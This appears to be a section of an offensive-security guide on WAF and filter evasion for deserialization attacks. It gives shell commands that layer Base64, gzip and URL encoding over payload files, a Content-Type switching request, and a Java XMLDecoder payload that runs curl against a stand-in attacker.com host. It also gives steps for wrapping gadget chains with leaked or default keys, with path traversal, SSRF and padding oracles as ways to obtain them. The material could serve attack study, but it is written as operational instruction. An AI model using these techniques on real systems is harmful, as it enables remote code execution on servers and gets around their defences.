# Evasion Techniques

### WAF and Filter Bypass

```bash
# Double Base64 -- changes byte pattern
cat payload.bin | base64 | base64 > double_encoded.txt

# Gzip before Base64 -- entirely different pattern
gzip -c payload.bin | base64 > compressed_payload.txt

# URL encoding
cat payload.bin | python3 -c "import sys,urllib.parse; print(urllib.parse.quote(sys.stdin.buffer.read()))"

# Unicode escaping for JSON payloads -- replace ASCII in $type with \uXXXX
# Parameter splitting -- some apps concatenate params before deserializing
```

### Content-Type Manipulation

Switch the delivery format to bypass format-specific WAF rules:

```http
POST /api/endpoint HTTP/1.1
Content-Type: application/x-java-serialized-object

[binary payload]
```

```xml
<?xml version="1.0"?>
<java class="java.beans.XMLDecoder">
  <object class="java.lang.Runtime" method="getRuntime">
    <void method="exec">
      <string>curl http://attacker.com/callback</string>
    </void>
  </object>
</java>
```

### Encoding Layers

Many applications apply multiple encoding layers. Wrap your payload to match:

1. Serialize the gadget chain.
2. Encrypt with a known or leaked key (session cookies, ViewState machine keys).
3. Apply HMAC if integrity checks exist (requires the signing key).
4. Base64 encode, then URL encode if delivered via query parameter.

When you lack the key, look for default keys in framework documentation, key
disclosure via path traversal or SSRF, or padding oracle attacks to encrypt without
the key.

---
